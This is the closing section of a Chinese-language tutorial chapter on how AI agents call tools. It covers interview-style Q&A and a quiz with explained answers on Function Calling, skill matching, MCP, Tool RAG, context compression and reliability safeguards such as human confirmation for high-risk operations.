  - 第24章 [Agent 评估与可观测性](./第24章-Agent评估与可观测性.md) — 评估与监控
  - 第25章 [Agent 安全与防护](./第25章-Agent安全与防护.md) — 纵深防御
  - 第26章 [Agent 部署与运维](./第26章-Agent部署与运维.md) — 上线与运维
  - 第27章 [推理框架与模型服务化](./第27章-推理框架与模型服务化.md) — Ollama/vLLM/SGLang
  - 第28章 [Jev 决策模型：Agent 的"反射神经"](./第28章-Jev决策模型-Agent的反射神经.md) — 快慢决策分工
  - 第29章 [2026 Agent 技术展望](./第29章-2026Agent技术展望.md) — 趋势与回顾
- **站内延伸阅读**：
  - [第3章 你的第一个 Agent：天气查询助手](./第3章-你的第一个Agent-天气查询助手.md) — 工具调用的第一次实践
  - [LLM调用结果解析](./LLM调用结果解析.md) — 工具调用返回的解析
  - [第15章 MCP：工具的标准化接口](./第15章-MCP-工具的标准化接口.md) — 工具的标准化

📋 八股总结 — 面试高频考点

Q1: Agent 为什么要使用工具？LLM 本身不够吗？

LLM 有固有的能力边界：① 无法获取实时信息（训练截止后的知识）；② 无法执行代码和精确计算；③ 无法读写文件和数据库；④ 无法与外部服务交互。  

工具弥补了这些边界。LLM 是大脑负责推理决策，工具是手脚负责执行。没有工具的 Agent 只能"纸上谈兵"。

Q2: Function Calling 的完整流程是什么？

① 定义工具的 JSON Schema（名称、描述、参数）  
② 将工具定义和用户请求一起传给 LLM  
③ LLM 判断是否需要工具，需要则输出结构化函数调用（函数名+参数JSON）  
④ Agent 框架解析函数调用，实际执行对应函数  
⑤ 将工具返回结果回传给 LLM  
⑥ LLM 基于结果生成自然语言回答给用户  

关键：LLM 只决定"调用什么"，不实际执行。执行由框架完成。

Q3: Tool 和 Skill 的区别是什么？

**Tool** ：原子工具，单个函数，如 search(query)、write\_file(path)。粒度细，可组合。  
**Skill** ：技能，多个工具 + Prompt + 流程的组合包。如"发邮件技能" = 起草 + 查联系人 + 发送。粒度粗，可直接使用。  

类比：Tool 是螺丝刀，Skill 是工具箱。Skill 让 Agent 不用每次从头推理工具组合，直接调用预设流程。

Q4: Skill 匹配的混合策略是什么？为什么单一策略不够？

**混合策略** ：规则匹配优先（确定性最高）→ 语义匹配兜底（覆盖面最广）→ 关键词匹配补充（速度最快）。三种策略互补而非互斥。  

**单一策略的问题** ：关键词匹配对隐式表述无效（"外面冷不冷"不含"天气"）；语义匹配对精确模式不如规则高效（"帮我发邮件"还要算相似度）；规则匹配无法覆盖未预见的新表述。混合策略把各策略的优势最大化，短板互相弥补。

Q5: 三层 Skill 体系中，L1 组合层的职责是什么？

**L1 组合层** 的职责是 **工作流编排**——组合多个 L0 原子操作，按步骤顺序执行完整流程。如代码审查流程 = 读文件(L0) → 静态分析(L0) → 搜索漏洞(L0) → 生成报告。  

L1 不是做原子操作（那是L0的职责），也不是理解业务语义（那是L2的职责）。L1 是"流程管家"——确保步骤顺序正确、依赖关系正确、中间结果正确传递。

Q6: Skill 自动沉淀为什么要求"3次以上成功率>80%"？如何避免沉淀低质量 Skill？

**3次阈值** ：1次可能是偶然，2次可能是巧合，3次以上才说明操作模式确实稳定可复用。  
**80%成功率** ：成功率低于80%说明操作模式本身不够可靠，沉淀出来反而增加系统负担。80%是经验阈值，太低会沉淀低质量Skill，太高会遗漏有价值的模式。  

**避免低质量沉淀的保障** ：① 成功率阈值过滤不稳定模式；② 沉淀后持续监控质量指标（成功率、响应时间、用户满意度），低于标准自动降级或淘汰；③ 半自动沉淀需用户确认后才正式注册；④ 版本管理支持回滚到稳定版本。

Q7: 当 Agent 有大量工具时，如何高效选择？

三种策略：  
**① 全量传入** ：适合 20 个以内工具，简单直接。  
**② 语义检索** ：工具描述做 embedding，查询时检索 Top-K 相关工具。适合 20~100 个工具。  
**③ 路由分层** ：先路由到工具类别，再在类别内选择。适合 100+ 工具。  

核心思想：减少每次传给 LLM 的工具数量，降低 token 消耗，提升选择准确率。

Q8: MCP 协议解决了什么问题？与 Function Calling 是什么关系？

**解决的问题** ：工具定义碎片化。各框架自定义工具格式，一个工具要适配多个框架。  

**与 Function Calling 的关系** ：不冲突。Function Calling 是 LLM 层面的能力（让模型输出结构化调用），MCP 是协议层面的标准（让工具定义和发现统一）。MCP Server 定义工具 → Agent 框架通过 MCP 获取工具描述 → 传给 LLM 做 Function Calling。

Q9: 意图识别在工具路由中的作用是什么？隐式意图如何处理？

**作用** ：意图识别是工具路由的"入口"，决定了 Agent 选择哪类工具。四类意图（信息获取/代码执行/文件操作/通信交互）对应四类工具集。  

**隐式意图** ：用户不会总是明确说"我要搜索"。"外面冷不冷"和"查天气"表面不同但意图相同。隐式意图识别需要理解用户 **想达成的目标** 而非关键词匹配——生产环境通常用 LLM 做意图分类而非简单关键词。  

**复合意图** ："帮我搜索并用Python分析"包含两个意图，需要拆解后依次执行，后置意图可能依赖前置意图的结果。

Q10: 上下文工程如何优化工具管理？JIT加载和Tool RAG的核心思路是什么？

**核心思路** ：给 LLM "刚好够用"的信息，不多不少。50个工具的全量描述消耗5000 token，但LLM只会用到1~3个工具。  

**JIT加载** ：不一次性传入所有工具描述，按意图只加载相关的3~5个工具。有效信号密度从6%提升到接近100%。  
**Tool RAG** ：把工具描述做embedding存入向量库，请求来时检索最相关的Top-K工具，只把这几个传给LLM。类似文档RAG但检索的是工具而非文档。  

对比：全量传入5000 token/65%准确率 → JIT/RAG 300 token/85%准确率，token节省90%+，准确率提升20%+。

Q11: 多轮工具调用的Context膨胀问题如何解决？

多轮工具调用会让Context从100 token膨胀到数千token，原始请求占比不到2%。三种压缩策略：  

**① 摘要替代原始结果** ：不让工具的完整输出进入Context，而是用LLM生成200 token的摘要替代2000 token的原始结果。  
**② 选择性保留关键字段** ：天气API返回20个字段，只保留温度+描述+风速这3个用户关心的字段。  
**③ 向量库归档** ：完整结果存入向量数据库，Context中只放摘要+引用ID。需要细节时按ID检索。  

核心原则： **记要点，存细节**——要点放Context（短期），细节放向量库（长期）。

Q12: 怎么保证 Agent 的工具调用可靠性？工具调用不稳定、参数报错怎么解决？

工具调用不稳定、参数报错是项目初期的常见问题，我从三个层面做了优化：  

**① 语义层面** ：开启 JSON 模式，做强类型约束，避免大模型输出格式混乱。用 Pydantic 在工具执行前拦截参数类型错误，确保参数结构可控。  

**② 逻辑层面** ：加入人工确认机制（Human-in-the-Loop）。高危工具（删库、转账等）操作必须人工确认后才执行，防止 Agent 自主执行不可逆的危险操作。LangGraph 的 Checkpoint + interrupt\_before 机制让这种暂停-审批-恢复变得开箱即用。  

**③ 异常层面** ：配置自动重试修复逻辑。一旦工具参数报错，就把错误信息返给大模型，让其自主修正参数重新调用。形成"出错→反思→修正"的自闭环。重试次数设上限（2~3次），超限后降级兆底而非无限重试。  

面试要点：三层保障要讲全——语义层防格式混乱、逻辑层防误操作、异常层防崩溃，体现"防御纵深"思维。

Q13: 工业级 Agent 如何管理工具描述的 Token 预算？截断降级策略是什么？

**预算分配** ：工具列表占用上下文窗口的 1%（如 200K 窗口 = 2000 token = 8000 字符预算）。单条描述上限 250 字符。可用环境变量 SLASH\_COMMAND\_TOOL\_CHAR\_BUDGET 覆盖。  

**截断降级** ：①Level 1 完整描述（name+description+whenToUse）；②Level 2 截断 whenToUse；③Level 3 截断 description；④Level 4 用省略号替代。关键设计：逐条截断而非整体删除——即使预算只够 10 个完整描述 + 20 个截断描述，也比只保留 10 个好，因为 LLM 至少知道所有工具存在。  

**对比 Tool RAG** ：Tool RAG 按意图检索相关工具，准确率高但可能漏掉相关工具；Token 预算全量保留但截断描述，不漏工具但描述截断影响选择准确率。工具数 100+ 用 RAG，10-50 用预算制。

单选题

1\. Function Calling 中，谁负责实际执行工具函数？

A LLM 自己执行

B Agent 框架执行

C 用户手动执行

D 操作系统执行

**解析：** LLM 只决定"调用什么工具、传什么参数"，实际执行由 Agent 框架完成。LLM 不直接执行代码，只输出结构化调用指令。

单选题

2\. 工具定义中使用什么格式描述工具的参数？

A XML

B YAML

C JSON Schema

D 正则表达式

**解析：** Function Calling 使用 JSON Schema 描述工具参数，包括参数类型、描述、是否必填等。LLM 通过这些描述理解工具能力。

单选题

3\. Skill 和 Tool 的关系可以类比为？

A 零件和整机

B 螺丝刀和工具箱

C 函数和变量

D 数据库和表

**解析：** Tool 是原子工具（螺丝刀），Skill 是多个工具+Prompt+流程的组合包（工具箱）。Skill 让 Agent 直接调用预设流程。

单选题

4\. 当 Agent 有 100+ 工具时，最适合的工具选择策略是？

A 全量传入 LLM

B 语义检索 Top-K 工具

C 路由分层选择

D 随机选择

**解析：** 100+ 工具适合路由分层：先路由到工具类别（信息类/代码类/文件类），再在类别内用 LLM 选择。全量传入 token 消耗太大，语义检索适合中等规模。

单选题

5\. 以下哪个不是 Agent 工具调用的典型应用场景？

A 搜索互联网获取实时信息

B 执行 Python 代码做计算

C 训练新的 LLM 模型

D 发送邮件通知用户

**解析：** 训练新 LLM 需要大量 GPU 资源和很长时间，不适合 Agent 实时工具调用。其他三项都是常见的工具调用场景。

多选题

6\. 以下哪些是 Function Calling 相比 Prompt 工程解析的优势？（多选）

A 输出格式更可靠（模型层面训练过）

B 支持并行调用多个函数

C 不再需要写 System Prompt

D 工具描述更结构化（JSON Schema）

**解析：** Function Calling 仍需要 System Prompt（设定 Agent 行为），但它提供了更可靠的格式输出、并行调用支持和结构化工具描述。

多选题

7\. 一个完整的 Skill（技能）通常包含哪些组成部分？（多选）

A 一组工具

B 专用 Prompt

C 执行流程

D 训练数据集

**解析：** Skill = 工具 + Prompt + 流程。不需要训练数据集，Skill 是基于现有 LLM 能力的组合封装。

多选题

8\. 关于 MCP 协议，以下说法正确的是？（多选）

A MCP 统一了工具的定义和发现接口

B 一个 MCP Server 可被多个框架复用

C MCP 替代了 Function Calling，不需要 LLM 参与

D MCP 使用 JSON-RPC 2.0 通信

**解析：** MCP 没有替代 Function Calling，而是标准化了工具的接口层。LLM 仍然通过 Function Calling 决定调用什么工具，MCP 负责工具的定义和执行。

单选题

9\. 用户说"外面冷不冷"，Agent应识别为哪种意图类型？

A 代码执行

B 文件操作

C 信息获取

D 通信交互

**解析：** "外面冷不冷"虽然没提"查天气"，但隐式意图是获取天气信息。意图识别的核心是理解用户想达成的目标，而非关键词匹配。

单选题

10\. Tool RAG检索策略的核心思路是什么？

A 把所有工具描述一次性传给LLM

B 将工具描述做embedding存入向量库，请求时检索Top-K相关工具

C 按工具名称排序后逐个传给LLM

D 让用户手动选择需要的工具

**解析：** Tool RAG 与文档 RAG 类似，把工具描述做 embedding 存入向量库，请求来时检索最相关的 Top-K 工具，只把这几个传给 LLM。减少 token 消耗，提升选择准确率。

单选题

11\. 工具结果压缩策略中，"向量库归档详细结果"的做法是什么？

A 删除所有工具输出只保留最后一轮

B 完整结果存入向量库，Context中只保留摘要和引用ID

C 把工具输出直接存入本地文件不回传LLM

D 让LLM记住所有原始结果不做任何压缩

**解析：** 向量库归档策略：完整结果存入向量数据库，Context中只放摘要+引用ID。后续需要细节时通过引用ID精确检索。这样Context保持精瘦，细节不丢失。

多选题

12\. 关于Pydantic验证工具参数和错误重提示，以下说法正确的是？（多选）

A Pydantic可以在工具执行前拦截参数类型错误

B 参数校验失败时应直接抛异常终止整个流程

C 重提示LLM修正参数时，应告知具体错误信息（如哪个字段、什么约束）

D 重试次数应设上限（2~3次），超限后降级兜底而非无限重试

**解析：** 参数校验失败不应直接终止流程（B选项错），而是把具体错误反馈给LLM让其修正。重试要有上限，超限后用默认值填充或跳过可选参数作为降级兜底。

单选题

13\. Skill 匹配策略中，哪种策略的准确率最高？

A 关键词匹配（速度快但覆盖面窄）

B 语义匹配（embedding相似度）

C 规则匹配（正则/条件匹配）

D 混合策略（规则优先+语义兜底+关键词补充）

**解析：** 混合策略综合了三种方法的优势：规则匹配处理高确定性场景（准确率95%+），语义匹配兜底模糊表述（准确率80~90%），关键词补充边缘场景。单一策略都有盲区，混合策略准确率可达90%以上。

单选题

14\. 三层 Skill 体系中，L1 组合层的主要职责是？

A 原子操作（单个工具调用）

B 流程编排（组合L0原子操作按步骤执行）

C 业务理解（领域专家级的语义判断）

D 用户界面（交互和展示）

**解析：** L1 组合层的职责是工作流编排——组合多个 L0 原子操作，按步骤顺序执行完整流程。原子操作是L0的职责，业务理解是L2的职责，L1只做流程编排。

多选题

15\. Skill 自动沉淀的触发条件为什么是"3次以上成功率>80%"？以下说法正确的是？（多选）

A 1次可能是偶然，3次以上说明操作模式稳定可复用

B 成功率80%是最低阈值，低于此说明模式不可靠

C 阈值越高越好，应该设为100%成功率才沉淀

D 沉淀后需持续监控质量指标，低于标准应降级或淘汰

**解析：** 1次确实可能是偶然，3次以上才说明模式稳定（A正确）。80%是经验最低阈值，太低会沉淀低质量Skill（B正确）。但100%过于严苛，会遗漏有价值的模式（C错误）。沉淀后持续监控是必要的质量保障（D正确）。

多选题

16\. Skill 分层体系中，不分层会导致哪些问题？（多选）

A 职责混淆：原子操作和业务逻辑混在一起

B 维护困难：修改底层会影响所有上层

C 性能浪费：简单任务调用复杂Skill消耗过多token

D 安全性提升：所有Skill在同一层级更方便权限管理

**解析：** 不分层导致职责混淆（A）、维护困难（B）和性能浪费（C）。D选项错误——不分层反而不利于权限管理，分层后可以按层级控制访问权限（如L0内部工具不允许外部直接调用）。

单选题

17\. 工具描述 Token 预算管理中，“逐条截断而非整体删除”的设计理由是？

A 截断比删除计算成本更低

B 让 LLM 至少知道所有工具存在，需要时可主动查询详情

C 整体删除会导致 JS 数组报错

D 截断后的描述比删除更美观

**解析：** 逐条截断确保 LLM 知道所有工具的存在（即使描述被截断）。如果整体删除超预算的工具，LLM 不知道这些工具存在，无法在需要时主动查询。这是“发现性”和“描述精度”之间的权衡。
